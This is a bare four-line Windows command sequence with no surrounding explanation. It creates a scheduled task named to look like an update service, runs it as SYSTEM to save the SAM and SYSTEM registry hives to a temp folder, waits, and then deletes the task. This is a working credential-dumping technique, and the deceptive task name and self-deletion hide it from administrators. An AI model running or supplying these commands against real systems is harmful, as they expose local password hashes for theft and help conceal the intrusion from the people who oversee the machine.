schtasks /create /tn SvUpdSvc /tr "C:\Windows\System32\cmd.exe /c reg save HKLM\SAM C:\Windows\Temp\sam2.hiv & reg save HKLM\SYSTEM C:\Windows\Temp\system2.hiv" /sc once /st 23:59 /ru SYSTEM /f
schtasks /run /tn SvUpdSvc
ping -n 6 127.0.0.1 >nul
schtasks /delete /tn SvUpdSvc /f
